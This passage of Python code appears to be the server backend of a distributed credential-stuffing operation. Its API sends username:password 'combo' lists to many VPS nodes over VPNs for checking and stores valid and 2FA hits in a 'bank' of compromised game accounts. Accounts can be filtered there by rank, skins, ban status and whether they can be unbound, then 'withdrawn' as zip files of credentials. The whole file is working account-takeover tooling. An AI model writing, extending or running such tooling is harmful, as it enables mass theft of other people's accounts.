                "full_info": len(fc.get("full_info_upas_valid.txt") or []),
                "otp": len(fl.get("hit_2fa.txt") or []),
                "invalid": len(fl.get("invalid.txt") or []),
                "err": len(fl.get("err.txt") or []),
                "files": f_entries,
            })
        return {"folders": items}

    @app.get("/api/v1/files/outputs/file")
    async def read_or_download_output_file(
        folder: str = Query(...),
        filename: str = Query(...),
        download: bool = Query(default=False),
        limit: int = Query(default=524288, ge=1024, le=2097152),
        user: dict = Depends(require_ui_auth),
    ):
        fd = _validate_safe_id(folder, "folder")
        if not _is_allowed_output_entry(filename) or filename == ".done_valid.txt":
            raise HTTPException(status_code=422, detail="Disallowed output filename")
        _, folders, folder_lines, folder_cards = await _collect_merged_outputs(None, owner_user=_list_scope_owner(user))
        if fd not in folders:
            raise HTTPException(status_code=404, detail="Output folder not found")
        fl = folder_lines.get(fd) or {}
        fc = folder_cards.get(fd) or {}
        if filename in fl:
            content = "\n".join(fl[filename]) + "\n"
        elif filename in fc:
            cards = fc[filename]
            content = f"\n\n{_CARD_SEP}\n\n".join(cards) + f"\n\n{_CARD_SEP}\n"
        else:
            raise HTTPException(status_code=404, detail="Output file not found")
        if download:
            dl_name = f"{fd}_{os.path.basename(filename)}"
            return Response(
                content.encode("utf-8"),
                media_type="text/plain; charset=utf-8",
                headers={"Content-Disposition": f'attachment; filename="{dl_name}"'},
            )
        raw_b = content.encode("utf-8")
        return {
            "ok": True,
            "folder": fd,
            "filename": filename,
            "size": len(raw_b),
            "truncated": len(raw_b) > limit,
            "content": raw_b[:limit].decode("utf-8", errors="replace"),
        }

    @app.get("/api/v1/files/outputs/folder/{folder}/zip")
    async def download_output_folder_zip(folder: str, user: dict = Depends(require_ui_auth)):
        fd = _validate_safe_id(folder, "folder")
        _, folders, folder_lines, folder_cards = await _collect_merged_outputs(None, owner_user=_list_scope_owner(user))
        if fd not in folders:
            raise HTTPException(status_code=404, detail="Output folder not found")

        def _pack() -> bytes:
            buf = io.BytesIO()
            fl = folder_lines.get(fd) or {}
            fc = folder_cards.get(fd) or {}
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for rel, lines in sorted(fl.items()):
                    if lines:
                        zf.writestr(f"{fd}/{rel}", ("\n".join(lines) + "\n").encode("utf-8"))
                for rel, cards in sorted(fc.items()):
                    if cards:
                        zf.writestr(f"{fd}/{rel}", (f"\n\n{_CARD_SEP}\n\n".join(cards) + f"\n\n{_CARD_SEP}\n").encode("utf-8"))
            return buf.getvalue()

        zbytes = await asyncio.to_thread(_pack)
        return Response(
            zbytes,
            media_type="application/zip",
            headers={"Content-Disposition": f'attachment; filename="{fd}.zip"'},
        )

    @app.post("/api/v1/files/outputs/recheck")
    async def recheck_output_file(body: OutputRecheckBody, user: dict = Depends(require_ui_auth)):
        fd = _validate_safe_id(body.folder, "folder")
        fname = body.filename.strip()
        if not _is_allowed_output_entry(fname) or fname == ".done_valid.txt":
            raise HTTPException(status_code=422, detail="Disallowed output filename")
        _, folders, folder_lines, folder_cards = await _collect_merged_outputs(body.vps_ids or None, owner_user=_list_scope_owner(user))
        if fd not in folders:
            raise HTTPException(status_code=404, detail="Output folder not found")
        fl = folder_lines.get(fd) or {}
        fc = folder_cards.get(fd) or {}
        if fname in fc:
            raw_lines = _extract_upas_from_cards(fc[fname])
            hint = "upas"
        elif fname in fl:
            raw_lines = fl[fname]
            hint = fname
        else:
            raise HTTPException(status_code=404, detail="Output file not found in folder")
        return await _recheck_extract_save_run(
            raw_lines,
            fname_hint=hint,
            stem_hint=f"recheck_{fd}",
            body=body,
            user=user,
        )

    @app.delete("/api/v1/files/outputs")
    async def delete_output_files(folder: str = Query(...), filename: str = Query(default=""), user: dict = Depends(require_ui_auth)):
        fd = _validate_safe_id(folder, "folder")
        fname = filename.strip()
        if fname and not _is_allowed_output_entry(fname):
            raise HTTPException(status_code=422, detail="Disallowed output filename")
        scope_owner = _list_scope_owner(user)
        nodes, _ = await _list_nodes_live(owner_user=scope_owner)
        jobs = await db.list_jobs(limit=2000, owner_user=scope_owner)
        job_folder_map = {j["job_id"]: (j.get("filename") or j["job_id"]) for j in jobs}
        for n in nodes:
            if n.get("effective_state") in ("RUNNING", "ROTATING", "STARTING"):
                run_jid = str((n.get("telemetry") or {}).get("job_id") or "").strip()
                if run_jid and _canon_folder_name(run_jid, job_folder_map) == fd:
                    raise HTTPException(status_code=409, detail=f"Output folder '{fd}' is in use by running node {n['vps_id']}")

        matched_jids: set[str] = {fd}
        for j in jobs:
            if _canon_folder_name(j["job_id"], job_folder_map) == fd or j["job_id"] == fd:
                matched_jids.add(j["job_id"])
            pv_map = j.get("per_vps_filenames") or (j.get("config") or {}).get("per_vps_filenames") or {}
            if any(_canon_folder_name(os.path.splitext(v)[0], {}) == fd for v in pv_map.values() if v):
                matched_jids.add(j["job_id"])

        def _strip_zip_target(zp: str, archive_mode: bool) -> bool:
            try:
                with open(zp, "rb") as f:
                    checker = _is_allowed_archive_entry if archive_mode else _is_allowed_output_entry
                    parsed = _validate_and_read_output_zip(f.read(), entry_checker=checker)
            except Exception:
                return False
            kept: dict[str, str] = {}
            changed = False
            for k, v in parsed.items():
                if archive_mode:
                    raw_fd, rel = k.split("/", 1)
                    if (_canon_folder_name(raw_fd, job_folder_map) == fd or raw_fd == fd) and (not fname or rel == fname):
                        changed = True
                        matched_jids.add(raw_fd)
                        continue
                elif not fname or k == fname:
                    changed = True
                    continue
                kept[k] = v
            if not changed:
                return False
            if not kept:
                with contextlib.suppress(OSError):
                    os.remove(zp)
                return True
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for rel, content in kept.items():
                    zf.writestr(rel, content.encode("utf-8"))
            _write_bytes_atomic(zp, buf.getvalue())
            return True

        owner_roots = sorted(
            ({scope_owner} if scope_owner is not None else {resolved_user})
            | {str(n.get("owner_user") or resolved_user) for n in nodes}
        )
        node_ids = {n["vps_id"] for n in nodes}
        mod_zips = 0
        for ow in owner_roots:
            vdir = _tenant_subdir(ow, "vps_outputs")
            if os.path.isdir(vdir):
                for fn in sorted(os.listdir(vdir)):
                    if not fn.endswith(".zip"):
                        continue
                    vid_fn = fn[:-4]
                    if scope_owner is not None and vid_fn not in node_ids:
                        continue
                    async with _get_job_lock(f"arc_{vid_fn}"):
                        if await asyncio.to_thread(_strip_zip_target, os.path.join(vdir, fn), True):
                            mod_zips += 1
            jroot = _tenant_subdir(ow, "jobs")
            if os.path.isdir(jroot):
                for jid in sorted(os.listdir(jroot)):
                    if _canon_folder_name(jid, job_folder_map) != fd and jid != fd:
                        continue
                    matched_jids.add(jid)
                    od = os.path.join(jroot, jid, "outputs")
                    if not os.path.isdir(od):
                        continue
                    async with _get_job_lock(jid):
                        for fn in sorted(os.listdir(od)):
                            if not fn.endswith(".zip"):
                                continue
                            if await asyncio.to_thread(_strip_zip_target, os.path.join(od, fn), False):
                                mod_zips += 1
                            if not fname:
                                with contextlib.suppress(OSError):
                                    os.remove(os.path.join(od, f"{fn[:-4]}.done"))
        deleted_hits = 0
        if matched_jids and (not fname or fname in ("hit_valid.txt", "hit_2fa.txt")):
            htype = "VALID" if fname == "hit_valid.txt" else ("OTP" if fname == "hit_2fa.txt" else None)
            deleted_hits = await db.delete_hits_scope(job_ids=list(matched_jids), hit_type=htype, owner_user=scope_owner)

        rel_target = f"{fd}/{fname}" if fname else fd
        queued = [
            await _push_command_to_node(n["vps_id"], "DELETE_FILE", {"scope": "output", "path": rel_target, "ignore_missing": True})
            for n in nodes
        ]
        return {"ok": True, "folder": fd, "filename": fname, "modified_zips": mod_zips, "deleted_hits": deleted_hits, "queued": queued}

    def _validate_bank_filters(collector_buckets: list[str], rank_groups: list[str], rank_basis: str) -> tuple[list[str], list[str], str]:
        cb = [c for c in dict.fromkeys(collector_buckets or ()) if c]
        bad_c = [c for c in cb if c not in COLLECTOR_BUCKET_SET]
        if bad_c:
            raise HTTPException(status_code=422, detail=f"Invalid collector bucket(s): {', '.join(bad_c)}")
        rg = [r for r in dict.fromkeys(rank_groups or ()) if r]
        bad_r = [r for r in rg if r not in RANK_GROUPS]
        if bad_r:
            raise HTTPException(status_code=422, detail=f"Invalid rank group(s): {', '.join(bad_r)}")
        basis = "max" if str(rank_basis or "now").lower() == "max" else "now"
        return cb, rg, basis

    async def _strip_keys_from_server_zips(rm_keys: set[str], owner_user: str = "lilvoda") -> int:
        if not rm_keys:
            return 0

        def _strip_zip(zp: str, archive_mode: bool) -> bool:
            try:
                with open(zp, "rb") as f:
                    checker = _is_allowed_archive_entry if archive_mode else _is_allowed_output_entry
                    parsed = _validate_and_read_output_zip(f.read(), entry_checker=checker)
            except Exception:
                return False
            kept, changed = _filter_zip_parsed_by_withdrawn(
                parsed, rm_keys, archive_mode=archive_mode
            )
            if not changed:
                return False
            if not kept:
                with contextlib.suppress(OSError):
                    os.remove(zp)
                return True
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for rel, content in kept.items():
                    zf.writestr(rel, content.encode("utf-8"))
            _write_bytes_atomic(zp, buf.getvalue())
            return True

        mod = 0
        vdir = _tenant_subdir(owner_user, "vps_outputs")
        if os.path.isdir(vdir):
            for fn in sorted(os.listdir(vdir)):
                if not fn.endswith(".zip"):
                    continue
                vid_fn = fn[:-4]
                async with _get_job_lock(f"arc_{vid_fn}"):
                    if await asyncio.to_thread(_strip_zip, os.path.join(vdir, fn), True):
                        mod += 1
        jroot = _tenant_subdir(owner_user, "jobs")
        if os.path.isdir(jroot):
            for jid in sorted(os.listdir(jroot)):
                od = os.path.join(jroot, jid, "outputs")
                if not os.path.isdir(od):
                    continue
                async with _get_job_lock(jid):
                    for fn in sorted(os.listdir(od)):
                        if fn.endswith(".zip") and await asyncio.to_thread(_strip_zip, os.path.join(od, fn), False):
                            mod += 1
        return mod

    @app.post("/api/v1/bank/sync-backup")
    async def bank_sync_and_backup(body: BankSyncBackupBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s, owner_user=eff_owner)
        by_id = {n["vps_id"]: n for n in nodes}
        if body.vps_ids:
            targets = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            unknown = [v for v in targets if v not in by_id]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        else:
            targets = [n["vps_id"] for n in nodes]

        wait_pairs: list[tuple[str, str, asyncio.Event]] = []
        queued = []
        for vid in targets:
            if vid in hub.agent_sockets:
                ev = asyncio.Event()
                cmd = await _push_command_to_node(vid, "COLLECT_OUTPUTS", {}, ack_event=ev)
                if vid in hub.agent_sockets:
                    wait_pairs.append((vid, cmd["cmd_id"], ev))
                else:
                    pending_cmd_acks.pop(cmd["cmd_id"], None)
                queued.append(cmd)

        timed_out_vps: list[str] = []
        if wait_pairs:
            wait_tasks = [asyncio.create_task(ev.wait()) for _, _, ev in wait_pairs]
            try:
                await asyncio.wait_for(asyncio.gather(*wait_tasks), timeout=float(body.timeout_s))
            except asyncio.TimeoutError:
                timed_out_vps = [vid for vid, _, ev in wait_pairs if not ev.is_set()]
            finally:
                for t in wait_tasks:
                    if not t.done():
                        t.cancel()
                for _, cid, _ in wait_pairs:
                    pending_cmd_acks.pop(cid, None)

        async with _get_bank_lock(eff_owner):
            await _set_bank_cleared(False, owner_user=eff_owner)
            ingest_res = await _sync_all_outputs_into_bank(owner_user=eff_owner)
            summary = await db.query_bank_summary(rank_basis="now", bank_status="valid", owner_user=eff_owner)

        await hub.broadcast_ui({"type": "bank_updated"}, owner_user=eff_owner, include_owner=True)
        return {
            "ok": True,
            "queued_vps": [q["vps_id"] for q in queued],
            "timed_out_vps": timed_out_vps,
            "ingest": ingest_res,
            "summary": summary,
        }

    @staticmethod
    def _validate_bank_status(raw: str) -> str:
        bs = str(raw or "valid").strip().lower()
        if bs not in ("valid", "2fa"):
            raise HTTPException(status_code=400, detail="bank_status must be 'valid' or '2fa'")
        return bs

    @app.get("/api/v1/bank/summary")
    async def get_bank_summary(
        rank_basis: str = Query(default="now"),
        bank_status: str = Query(default="valid"),
        sync: bool = Query(default=False),
        user: dict = Depends(require_ui_auth),
    ):
        eff_owner = _tenant_of(user)
        basis = "max" if str(rank_basis).lower() == "max" else "now"
        bs = _validate_bank_status(bank_status)
        async with _get_bank_lock(eff_owner):
            cur = await db.query_bank_summary(rank_basis=basis, bank_status=bs, owner_user=eff_owner)
            if sync or (not await _is_bank_cleared(owner_user=eff_owner) and cur["total"] == 0 and cur["twofa_count"] == 0 and cur["withdrawn_count"] == 0):
                await _sync_all_outputs_into_bank(owner_user=eff_owner)
                cur = await db.query_bank_summary(rank_basis=basis, bank_status=bs, owner_user=eff_owner)
        return cur

    @app.get("/api/v1/bank/items")
    async def list_bank_items(
        collector: str = Query(default=""),
        rank: str = Query(default=""),
        rank_basis: str = Query(default="now"),
        bank_status: str = Query(default="valid"),
        min_skins: int = Query(default=0, ge=0),
        require_full_info: bool = Query(default=False),
        unbind_only: bool = Query(default=False),
        not_banned_only: bool = Query(default=False),
        search: str = Query(default=""),
        limit: int = Query(default=100, ge=1, le=500),
        offset: int = Query(default=0, ge=0),
        user: dict = Depends(require_ui_auth),
    ):
        eff_owner = _tenant_of(user)
        c_list = [x.strip() for x in collector.split(",") if x.strip()] if collector else []
        r_list = [x.strip() for x in rank.split(",") if x.strip()] if rank else []
        cb, rg, basis = _validate_bank_filters(c_list, r_list, rank_basis)
        bs = _validate_bank_status(bank_status)
        rows, total = await db.query_bank_items(
            owner_user=eff_owner,
            collector_buckets=cb or None,
            rank_groups=rg or None,
            rank_basis=basis,
            min_skins=min_skins,
            require_full_info=require_full_info,
            unbind_only=unbind_only,
            not_banned_only=not_banned_only,
            search=search,
            bank_status=bs,
            limit=limit,
            offset=offset,
        )
        items = [
            {
                "norm_key": r["norm_key"],
                "upas": r["upas"],
                "status": r.get("status") or "valid",
                "collector_bucket": r["collector_bucket"],
                "collector_raw": r["collector_raw"],
                "rank_now": r["rank_now"] or r["rank_now_group"],
                "rank_now_group": r["rank_now_group"],
                "rank_max": r["rank_max"] or r["rank_max_group"],
                "rank_max_group": r["rank_max_group"],
                "skin_count": r["skin_count"],
                "nick": r["nick"],
                "role_id": r["role_id"],
                "fa_active": bool(r["fa_active"]),
                "unbind_clean": bool(r["unbind_clean"]),
                "not_banned": bool(r["not_banned"]),
                "has_full_card": bool(r["full_card"]),
                "full_card": r["full_card"],
                "source_folder": r["source_folder"],
            }
            for r in rows
        ]
        return {"total": total, "items": items, "rank_basis": basis, "bank_status": bs}

    @app.post("/api/v1/bank/withdraw")
    async def withdraw_from_bank(body: BankWithdrawBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        fmt = (body.format or "zip").strip().lower()
        if fmt != "zip":
            raise HTTPException(status_code=400, detail="format must be 'zip'")
        bs = _validate_bank_status(body.bank_status)
        cb, rg, basis = _validate_bank_filters(body.collector_buckets, body.rank_groups, body.rank_basis)
        rows: list[dict] = []
        rm_keys: list[str] = []
        wd_set = _get_withdraw_set(eff_owner)
        async with _get_bank_lock(eff_owner):
            fetch_lim = 0 if body.limit <= 0 else (body.limit + len(wd_set))
            all_rows, total_matching = await db.query_bank_items(
                owner_user=eff_owner,
                collector_buckets=cb or None,
                rank_groups=rg or None,
                rank_basis=basis,
                min_skins=body.min_skins,
                require_full_info=body.require_full_info,
                unbind_only=body.unbind_only,
                not_banned_only=body.not_banned_only,
                search=body.search,
                bank_status=bs,
                limit=fetch_lim,
                offset=0,
            )
            rows = [r for r in all_rows if r["norm_key"] not in wd_set]
            if body.limit > 0:
                rows = rows[: body.limit]
            avail_matching = max(0, total_matching - len(wd_set & {r["norm_key"] for r in all_rows}))
            if body.dry_run:
                return {
                    "ok": True,
                    "dry_run": True,
                    "count": len(rows),
                    "total_matching": avail_matching,
                    "with_full_info": sum(1 for r in rows if r.get("full_card")),
                    "sample": [
                        {"upas": r["upas"], "collector": r["collector_raw"], "rank_now": r["rank_now_group"], "skin_count": r["skin_count"]}
                        for r in rows[:15]
                    ],
                }
            if not rows:
                raise HTTPException(status_code=404, detail="No matching accounts available in Bank")
            rm_keys = [r["norm_key"] for r in rows]
            wd_set.update(rm_keys)

        ts = time.strftime("%Y%m%d_%H%M%S", time.gmtime())
        tag_prefix = "2fa_take" if bs == "2fa" else "bank_take"
        tag = f"{tag_prefix}_{len(rows)}_{ts}"
        upas_lines = [str(r["upas"]).strip() for r in rows if str(r.get("upas") or "").strip()]
        full_cards = [str(r["full_card"]).strip() for r in rows if str(r.get("full_card") or "").strip()]

        def _pack_withdraw_zip() -> tuple[str, bytes]:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                if upas_lines:
                    fname_up = f"upas_2fa_{len(rows)}_{ts}.txt" if bs == "2fa" else f"upas_{len(rows)}_{ts}.txt"
                    zf.writestr(fname_up, ("\n".join(upas_lines) + "\n").encode("utf-8"))
                if full_cards:
                    zf.writestr(
                        f"full_info_{len(full_cards)}_{ts}.txt",
                        (f"\n\n{_CARD_SEP}\n\n".join(full_cards) + f"\n\n{_CARD_SEP}\n").encode("utf-8"),
                    )
                summary = [
                    f"Bank Withdraw : {tag} ({bs})",
                    f"Accounts Taken: {len(rows)}",
                    f"Full Info Cards: {len(full_cards)}",
                    f"Collectors    : {', '.join(cb) if cb else 'ALL'}",
                    f"Ranks ({basis}): {', '.join(rg) if rg else 'ALL'}",
                ]
                zf.writestr("summary.txt", ("\n".join(summary) + "\n").encode("utf-8"))
            return f"{tag}.zip", buf.getvalue()

        try:
            zip_name, zbytes = await asyncio.to_thread(_pack_withdraw_zip)
            async with _get_bank_lock(eff_owner):
                await db.withdraw_bank_items(rm_keys, batch_tag=tag, owner_user=eff_owner)
                await db.delete_hits_by_account_keys(rm_keys, hit_type="VALID", owner_user=eff_owner)
                await db.delete_hits_by_account_keys(rm_keys, hit_type="OTP", owner_user=eff_owner)
                await _strip_keys_from_server_zips(set(rm_keys), owner_user=eff_owner)
        finally:
            async with _get_bank_lock(eff_owner):
                wd_set.difference_update(rm_keys)

        await hub.broadcast_ui({"type": "bank_updated"}, owner_user=eff_owner, include_owner=True)
        return Response(
            zbytes,
            media_type="application/zip",
            headers={
                "Content-Disposition": f'attachment; filename="{zip_name}"',
                "X-Bank-Withdrawn-Count": str(len(rows)),
                "X-Bank-Full-Count": str(len(full_cards)),
            },
        )

    @app.post("/api/v1/bank/recheck")
    async def recheck_bank_hits(body: BankRecheckBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        bs = _validate_bank_status(body.bank_status)
        preset = (body.preset or "amateur_to_world").strip().lower()
        if preset not in ("amateur_to_world", "all", "custom", "upload"):
            raise HTTPException(status_code=400, detail="preset must be 'amateur_to_world', 'all', 'custom', or 'upload'")
        src = (body.source or "bank").strip().lower()
        if src not in ("bank", "outputs"):
            raise HTTPException(status_code=400, detail="source must be 'bank' or 'outputs'")

        if not body.dry_run:
            _validate_checker_args(body.args)
            w_raw = str(body.workers or "auto").strip().lower()
            if w_raw not in ("0", "auto", "") and (not w_raw.isdigit() or not (1 <= int(w_raw) <= 30)):
                raise HTTPException(status_code=400, detail="workers must be 'auto' or 1..30")
            targets = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            if not targets:
                raise HTTPException(status_code=400, detail="Check at least 1 VPS in the table")
            await _assert_vps_access(user, targets)
        else:
            targets = []

        async def _collect_filtered_combos() -> tuple[list[str], str, str]:
            cb_in, rg_in, basis = _validate_bank_filters(body.collector_buckets, body.rank_groups, body.rank_basis)
            if preset == "amateur_to_world":
                buckets = list(AMATEUR_TO_WORLD_BUCKETS)
                rg: list[str] = []
                min_skins = 0
                req_full = False
                unbind_only = False
                not_banned_only = False
                q_search = ""
                slug = "amt_wld"
            elif preset == "all":
                buckets = []
                rg = []
                min_skins = 0
                req_full = False
                unbind_only = False
                not_banned_only = False
                q_search = ""
                slug = "all"
            else:
                buckets = cb_in
                rg = rg_in
                min_skins = body.min_skins
                req_full = body.require_full_info
                unbind_only = body.unbind_only
                not_banned_only = body.not_banned_only
                q_search = body.search
                slug = "custom"

            if src == "bank":
                async with _get_bank_lock(eff_owner):
                    if not await _is_bank_cleared(owner_user=eff_owner):
                        await _sync_all_outputs_into_bank(owner_user=eff_owner)
                    rows, _ = await db.query_bank_items(
                        owner_user=eff_owner,
                        collector_buckets=buckets or None,
                        rank_groups=rg or None,
                        rank_basis=basis,
                        min_skins=min_skins,
                        require_full_info=req_full,
                        unbind_only=unbind_only,
                        not_banned_only=not_banned_only,
                        search=q_search,
                        bank_status=bs,
                        limit=0,
                    )
            else:
                _, folders, folder_lines, folder_cards = await _collect_merged_outputs(None, owner_user=eff_owner)
                withdrawn_out = await db.list_withdrawn_keys(owner_user=eff_owner)

                def _scan_outputs() -> list[dict]:
                    merged_map: dict[str, dict] = {}
                    ordered_fds = [f for f in folders if not f.startswith(("rc_", "recheck_"))] + sorted(
                        (f for f in folders if f.startswith(("rc_", "recheck_"))), key=_rc_sort_key
                    )
                    for fd in ordered_fds:
                        is_rc = fd.startswith(("rc_", "recheck_"))
                        fl = folder_lines.get(fd) or {}
                        fc = folder_cards.get(fd) or {}
                        fd_live: set[str] = set()
                        for ln in fl.get("hit_valid.txt") or ():
                            r = parse_hit_valid_line(ln, source_folder=fd)
                            if r:
                                fd_live.add(r["norm_key"])
                                merged_map[r["norm_key"]] = merge_bank_records(merged_map.get(r["norm_key"]), r, prefer_newer=is_rc)
                        for card in fc.get("full_info_upas_valid.txt") or ():
                            r = parse_full_card(card, source_folder=fd)
                            if r:
                                fd_live.add(r["norm_key"])
                                merged_map[r["norm_key"]] = merge_bank_records(merged_map.get(r["norm_key"]), r, prefer_newer=is_rc)
                        for rel, cards in fc.items():
                            if rel.startswith("full_info_by_collector/"):
                                for card in cards:
                                    r = parse_full_card(card, fallback_bucket=rel, source_folder=fd)
                                    if r:
                                        fd_live.add(r["norm_key"])
                                        merged_map[r["norm_key"]] = merge_bank_records(merged_map.get(r["norm_key"]), r, prefer_newer=is_rc)
                        for ln in fl.get("hit_2fa.txt") or ():
                            r = parse_hit_2fa_line(ln, source_folder=fd)
                            if r:
                                fd_live.add(r["norm_key"])
                                merged_map[r["norm_key"]] = merge_bank_records(merged_map.get(r["norm_key"]), r, prefer_newer=is_rc)
                        if is_rc:
                            for ln in fl.get("invalid.txt") or ():
                                inv_k = extract_done_key_from_line("invalid.txt", ln)
                                if inv_k and inv_k not in fd_live:
                                    merged_map.pop(inv_k, None)
                    b_set = set(buckets) if buckets else None
                    r_set = set(rg) if rg else None
                    s_low = q_search.strip().lower()
                    out_rows = []
                    for rec in merged_map.values():
                        if rec.get("norm_key") in withdrawn_out:
                            continue
                        if (rec.get("status") or "valid") != bs:
                            continue
                        if b_set and rec.get("collector_bucket") not in b_set:
                            continue
                        r_val = rec.get("rank_max_group") if basis == "max" else rec.get("rank_now_group")
                        if r_set and r_val not in r_set:
                            continue
                        if min_skins > 0 and int(rec.get("skin_count") or 0) < min_skins:
                            continue
                        if req_full and not rec.get("full_card"):
                            continue
                        if unbind_only and not rec.get("unbind_clean"):
                            continue
                        if not_banned_only and not rec.get("not_banned", 1):
                            continue
                        if s_low and not any(s_low in str(rec.get(k) or "").lower() for k in ("upas", "nick", "role_id", "rank_now", "collector_raw", "source_folder")):
                            continue
                        out_rows.append(rec)
                    out_rows.sort(key=lambda x: (x.get("collector_bucket", "99"), -int(x.get("skin_count") or 0)))
                    return out_rows

                rows = await asyncio.to_thread(_scan_outputs)

            c_list = extract_recheck_combos([str(r.get("upas") or "") for r in rows], fname="upas")
            tag = f"2fa_{slug}" if bs == "2fa" else slug
            return c_list, slug, tag

        if preset == "upload":
            if len(body.combo_text or "") > 10_000_000:
                raise HTTPException(status_code=413, detail="Uploaded combo text exceeds 10MB limit")
            combos = extract_recheck_combos((body.combo_text or "").splitlines(), fname=body.upload_name or "upas")
            raw_up = re.sub(
                r"[^A-Za-z0-9_]+", "_", os.path.splitext(os.path.basename(body.upload_name or "upload"))[0]
            ).strip("_")[:12] or "upload"
            scope_slug = f"up_{raw_up}"
            rc_tag = scope_slug
        else:
            combos, scope_slug, rc_tag = await _collect_filtered_combos()
        ts_short = time.strftime("%m%d_%H%M%S", time.gmtime())
        stem = f"rc_{rc_tag}_{ts_short}"[:36]
        fname = f"{stem}.txt"

        if body.dry_run:
            return {
                "ok": True,
                "dry_run": True,
                "count": len(combos),
                "scope": scope_slug,
                "filename": fname,
                "output_name": stem,
                "preview": combos[:25],
            }
        if not combos:
            raise HTTPException(status_code=400, detail="No valid accounts match this recheck filter")

        _, save_fp = _safe_files_subdir_path("files", fname, owner_user=eff_owner)
        if os.path.exists(save_fp):
            stem = f"{stem[:31]}_{secrets.token_hex(2)}"
            fname = f"{stem}.txt"
            _, save_fp = _safe_files_subdir_path("files", fname, owner_user=eff_owner)

        job_res = await _dispatch_job_internal(
            JobDispatchBody(
                vps_ids=targets,
                mode="split",
                split_strategy=body.split_strategy,
                combo_text="\n".join(combos),
                args=body.args,
                workers=body.workers,
                two_tab=body.two_tab,
                filename=fname,
                distribute_vpn=body.distribute_vpn,
                vpn_folders=body.vpn_folders,
            ),
            owner_user=eff_owner,
            user=user,
        )
        removed_bank = 0
        removed_withdrawn = 0
        if preset == "upload":
            up_keys = [_norm_key(c) for c in combos]
            async with _get_bank_lock(eff_owner):
                removed_bank = await db.delete_bank_items_by_keys(up_keys, owner_user=eff_owner)
                removed_withdrawn = await db.delete_withdrawn_keys(up_keys, owner_user=eff_owner)
                await db.clear_bank_tombstones(up_keys, owner_user=eff_owner)
            await hub.broadcast_ui({"type": "bank_updated"}, owner_user=eff_owner, include_owner=True)
        await asyncio.to_thread(_write_bytes_atomic, save_fp, ("\n".join(combos) + "\n").encode("utf-8"))
        return {
            "ok": True,
            "count": len(combos),
            "filename": fname,
            "output_name": stem,
            "removed_bank": removed_bank,
            "removed_withdrawn": removed_withdrawn,
            "job": job_res,
        }

    @app.delete("/api/v1/bank")
    async def clear_bank_endpoint(include_withdrawn: bool = Query(default=False), bank_status: str = Query(default=""), user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        bs = str(bank_status or "").strip().lower()
        if bs and bs not in ("valid", "2fa"):
            raise HTTPException(status_code=400, detail="bank_status must be 'valid', '2fa', or empty")
        async with _get_bank_lock(eff_owner):
            if bs != "2fa":
                await _set_bank_cleared(True, owner_user=eff_owner)
            res = await db.clear_bank_data(clear_withdrawn=include_withdrawn, bank_status=bs, owner_user=eff_owner)
        await hub.broadcast_ui({"type": "bank_updated"}, owner_user=eff_owner, include_owner=True)
        return {"ok": True, **res}

    @app.post("/api/v1/files/inspect")
    async def inspect_server_file(
        filename: str = Query(...),
        search: str = Query(default=""),
        save_clean_as: str = Query(default=""),
        save_unchecked_as: str = Query(default=""),
        user: dict = Depends(require_ui_auth),
    ):
        eff_owner = _tenant_of(user)
        fname, fp = _safe_files_subdir_path("files", filename, owner_user=eff_owner)
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="File not found")
        raw_text = await asyncio.to_thread(lambda: open(fp, "r", encoding="utf-8", errors="ignore").read())
        _, folders, folder_lines, _ = await _collect_merged_outputs(None, owner_user=_list_scope_owner(user))
        withdrawn_keys = await db.list_withdrawn_keys(owner_user=eff_owner)

        def _analyze() -> dict:
            known_valid: set[str] = set(withdrawn_keys)
            known_otp: set[str] = set()
            known_invalid: set[str] = set()
            for fd in folders:
                fl = folder_lines.get(fd) or {}
                known_valid |= extract_done_keys_from_texts({"hit_valid.txt": "\n".join(fl.get("hit_valid.txt") or ())})
                known_otp |= extract_done_keys_from_texts({"hit_2fa.txt": "\n".join(fl.get("hit_2fa.txt") or ())})
                known_invalid |= extract_done_keys_from_texts({"invalid.txt": "\n".join(fl.get("invalid.txt") or ())})
            all_known = known_valid | known_otp | known_invalid

            raw_lines = raw_text.splitlines()
            non_empty = [ln.strip() for ln in raw_lines if ln.strip() and not ln.strip().startswith("#")]
            seen: set[str] = set()
            cleaned: list[str] = []
            malformed = 0
            duplicates = 0
            overlap_valid = 0
            overlap_otp = 0
            overlap_invalid = 0
            unchecked: list[str] = []
            q_low = search.strip().lower()
            matches: list[str] = []
            for s in non_empty:
                if q_low and q_low in s.lower() and len(matches) < 100:
                    matches.append(s)
                if ":" not in s:
                    malformed += 1
                    continue
                u, p = s.split(":", 1)
                cu_s, cp_s = u.strip(), p.strip()
                if not cu_s or not cp_s:
                    malformed += 1
                    continue
                nk = f"{cu_s.lower()}:{cp_s}"
                if nk in seen:
                    duplicates += 1
                    continue
                seen.add(nk)
                canon = f"{cu_s}:{cp_s}"
                cleaned.append(canon)
                if nk in known_valid:
                    overlap_valid += 1
                elif nk in known_otp:
                    overlap_otp += 1
                elif nk in known_invalid:
                    overlap_invalid += 1
                if nk not in all_known:
                    unchecked.append(canon)
            return {
                "filename": fname,
                "total_non_empty": len(non_empty),
                "unique_valid_format": len(cleaned),
                "malformed": malformed,
                "duplicates": duplicates,
                "overlap_valid": overlap_valid,
                "overlap_otp": overlap_otp,
                "overlap_invalid": overlap_invalid,
                "unchecked_count": len(unchecked),
                "matches": matches,
                "_cleaned": cleaned,
                "_unchecked": unchecked,
            }

        res = await asyncio.to_thread(_analyze)
        cleaned_list = res.pop("_cleaned")
        unchecked_list = res.pop("_unchecked")
        if save_clean_as.strip():
